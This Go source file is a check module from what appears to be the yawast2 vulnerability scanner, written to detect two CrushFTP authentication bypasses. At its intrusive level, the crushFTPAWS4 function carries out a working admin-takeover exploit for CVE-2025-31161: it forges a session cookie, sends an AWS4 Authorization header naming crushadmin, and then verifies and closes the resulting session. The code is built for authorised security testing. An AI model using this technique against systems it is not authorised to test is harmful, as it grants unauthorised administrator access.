package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(CrushFTP{}) }

const (
	ruleCrushFTPAWS4 = "app.crushftp.cve-2025-31161"
	ruleCrushFTPAS2  = "app.crushftp.cve-2025-54309"
)

// crushFTPBuild is the web interface's build, with its date, on the login
// page's scripts (?v=11.W.660-2025_03_13_07_52); newer builds hide it.
var crushFTPBuild = regexp.MustCompile(`\?v=(\d+\.W\.\d+-(\d{4}_\d{2}_\d{2}))`)

var (
	// crushFTPAWS4Last is 11.3.0's build date, affected by CVE-2025-31161;
	// the fix (10.8.4, 11.3.1) came days later, so only builds up to it
	// are reported.
	crushFTPAWS4Last = time.Date(2025, 3, 13, 0, 0, 0, 0, time.UTC)
	// crushFTPAS2Fixed: builds from July 2025 on fix CVE-2025-54309.
	crushFTPAS2Fixed = time.Date(2025, 7, 1, 0, 0, 0, 0, time.UTC)
)

// CrushFTP checks CrushFTP's web interface for two authentication
// bypasses exploited widely (CISA KEV).
//
// CVE-2025-31161 (10 before 10.8.4, 11 before 11.3.1): an Authorization
// header of AWS4-HMAC-SHA256 Credential=<user>/ is taken as that user's
// sign-in. At --level intrusive the check sends it, naming crushadmin
// (the default administrator), with a random CrushAuth cookie (its last
// four characters as c2f): the server drops that connection, but the
// cookie is then crushadmin's session, which getUsername reads back
// (certain). The check signs that session out at once. Before that,
// getUsername with the same cookie and no header must fail.
//
// From the web interface's build date (on the login page's scripts), at
// any level: CVE-2025-31161 for builds up to 11.3.0's (March 13, 2025),
// and CVE-2025-54309 (AS2 validation without the DMZ proxy, 10 before
// 10.8.5, 11 before 11.3.4_23; its proof is a race) for builds before July
// 2025. Firm; newer builds hide the date.
//
// Validated on 11.3.0, 11.3.3 and 11.5.5 in test/labs/crushftp.
type CrushFTP struct{}

func (CrushFTP) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.crushftp",
		Name: "CrushFTP authentication bypasses (CVE-2025-31161, CVE-2025-54309)",
		Description: "On CrushFTP, reports both bypasses from the web interface's build date; at --level intrusive, " +
			"signs in as crushadmin with an AWS4 Authorization header naming it (CVE-2025-31161), reads the session's " +
			"user back, and signs it out.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Escalates: []engine.Escalation{{Level: engine.Intrusive, Adds: "Signs in as crushadmin with an AWS4 Authorization " +
			"header naming it (CVE-2025-31161), reads the session's user back, and signs that session out."}},
		Tags:  []string{"apps", "crushftp", "auth"},
		Rules: []string{ruleCrushFTPAWS4, ruleCrushFTPAS2},
	}
}

func (CrushFTP) Run(ctx context.Context, env *engine.Env) error {
	login, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/WebInterface/login.html"}).String())
	if err != nil || login.Response.StatusCode != http.StatusOK || !bytes.Contains(login.Body, []byte("CrushFTP")) {
		return nil
	}
	proven := false
	if env.Allows(engine.Intrusive) {
		proven = crushFTPAWS4(ctx, env)
	}
	m := crushFTPBuild.FindSubmatch(login.Body)
	if m == nil {
		return nil
	}
	built, err := time.Parse("2006_01_02", string(m[2]))
	if err != nil {
		return nil
	}
	for _, c := range []struct {
		rule, shown string
		affected    bool
	}{
		{ruleCrushFTPAWS4, "an AWS4 Authorization header naming a user signs in as that user (fixed in 10.8.4 and 11.3.1; " +
			"--level intrusive proves it)", !proven && !built.After(crushFTPAWS4Last)},
		{ruleCrushFTPAS2, "AS2 validation, without the DMZ proxy, lets anyone reach the admin interface (fixed in 10.8.5 " +
			"and 11.3.4_23; not tried: the proof is a race)", built.Before(crushFTPAS2Fixed)},
	} {
		if !c.affected {
			continue
		}
		ev := login.Evidence()
		ev.Highlight = string(m[0])
		ev.Data = map[string]string{"build": string(m[1]), "shown": "CrushFTP web build " + string(m[1]) + ": " + c.shown}
		env.Emit(finding.Finding{RuleID: c.rule, Confidence: finding.ConfidenceFirm,
			Location: finding.Location{URL: login.Request.URL.String(), Method: http.MethodGet}, Evidence: ev})
	}
	return nil
}

// crushFTPAWS4 signs in as crushadmin with the AWS4 header, reads the
// session's user, signs out, and reports it (CVE-2025-31161).
func crushFTPAWS4(ctx context.Context, env *engine.Env) bool {
	c2f := strings.ToLower(inject.Letters(4))
	cookie := "CrushAuth=" + time.Now().Format("20060102") + inject.Token(5) + "_" + inject.Letters(26) + c2f + "; currentAuth=" + c2f
	sctx := httpx.WithSession(ctx, &httpx.Session{Cookie: cookie, Secrets: []string{cookie}})
	fn := env.Target.ResolveReference(&url.URL{Path: "/WebInterface/function/"})
	call := func(ctx context.Context, command string, header bool) *httpx.Exchange {
		u := *fn
		u.RawQuery = "command=" + command + "&c2f=" + c2f
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, u.String(), nil)
		if err != nil {
			return nil
		}
		if header {
			req.Header.Set("Authorization", "AWS4-HMAC-SHA256 Credential=crushadmin/")
		}
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return nil
		}
		return ex
	}
	before := call(sctx, "getUsername", false)
	if before == nil || !bytes.Contains(before.Body, []byte("<response>failure</response>")) {
		return false // a session already, or not this API
	}
	call(sctx, "getUsername", true) // the server drops this connection
	ex := call(sctx, "getUsername", false)
	if ex == nil || !bytes.Contains(ex.Body, []byte("<response>success</response>")) ||
		!bytes.Contains(ex.Body, []byte("<username>crushadmin</username>")) {
		return false
	}
	signedOut := "no"
	if out := call(httpx.OwnSignOut(httpx.Unwatched(sctx)), "logout", false); out != nil && out.Response.StatusCode < 400 {
		signedOut = "yes"
	}
	ev := ex.Evidence()
	ev.Payload = "Authorization: AWS4-HMAC-SHA256 Credential=crushadmin/ (with a random CrushAuth cookie)"
	ev.Highlight = "<username>crushadmin</username>"
	ev.Related = append(ev.Related, before.Exchange("The same cookie before the header: no session"))
	ev.Data = map[string]string{"shown": "an AWS4 Authorization header naming crushadmin made yawast's random cookie " +
		"crushadmin's session: getUsername answered crushadmin", "signed_out": signedOut}
	env.Emit(finding.Finding{RuleID: ruleCrushFTPAWS4, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: fn.String(), Method: http.MethodGet, Parameter: "Authorization", ParameterIn: "header"},
		Evidence: ev})
	return true
}
